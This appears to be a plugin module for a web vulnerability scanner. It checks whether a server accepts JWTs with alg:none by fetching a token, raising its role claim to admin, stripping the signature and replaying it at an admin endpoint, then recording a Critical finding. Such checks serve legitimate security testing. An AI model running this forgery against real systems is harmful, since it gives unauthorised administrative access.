'use strict';
const util = require('../util');

module.exports = {
  id: 'jwt-none',
  name: 'JWT alg:none accepted',
  category: 'API',
  severity: 'Critical',
  description: 'Fetches a legitimate token, rewrites the header to alg:none, elevates the role claim and replays it at the admin endpoint. If the server accepts the unsigned token, authentication is forgeable without a secret.',
  tags: ['jwt', 'auth-bypass', 'api'],
  params: [
    { name: 'tokenPath', label: 'Token endpoint', default: '/jwt/token', placeholder: '/api/token' },
    { name: 'adminPath', label: 'Protected endpoint', default: '/jwt/admin', placeholder: '/api/admin' },
    { name: 'roleField', label: 'Role claim', default: 'role' },
    { name: 'adminValue', label: 'Admin value', default: 'admin' },
  ],
  async run(ctx) {
    const tokenPath = String(ctx.params.tokenPath || '/jwt/token');
    const adminPath = String(ctx.params.adminPath || '/jwt/admin');
    const roleField = String(ctx.params.roleField || 'role');
    const adminValue = String(ctx.params.adminValue || 'admin');
    const tokenRes = await ctx.http(tokenPath);
    if (!tokenRes.ok) { ctx.log(`token request failed: ${tokenRes.error}`); return; }
    const tokenMatch = /eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*/.exec(String(tokenRes.body || ''));
    if (!tokenMatch) { ctx.log('no JWT in token response'); return; }
    const decoded = util.decodeJwt(tokenMatch[0]);
    if (!decoded) { ctx.log('token did not decode'); return; }
    const payload = { ...decoded.payload, [roleField]: adminValue };
    const forged = util.forgeNoneJwt(payload);
    ctx.log(`token alg=${decoded.header.alg}, replaying alg:none to ${adminPath}`);
    const res = await ctx.http(adminPath, { headers: { Authorization: `Bearer ${forged}` } });
    if (!res.ok) { ctx.log(`admin request failed: ${res.error}`); return; }
    const body = String(res.body || '');
    const accepted = res.status >= 200 && res.status < 300 && !/invalid|unauthorized|forbidden/i.test(body);
    ctx.log(`alg:none → ${res.status} accepted=${accepted}`);
    if (!accepted) return;
    ctx.finding({
      severity: 'Critical',
      title: 'JWT alg:none accepted (authentication bypass)',
      endpoint: res.url,
      payload: 'alg:none',
      confidence: 'confirmed',
      evidence: { status: res.status, originalAlg: decoded.header.alg, role: adminValue, sample: body.slice(0, 500) },
    });
  },
};
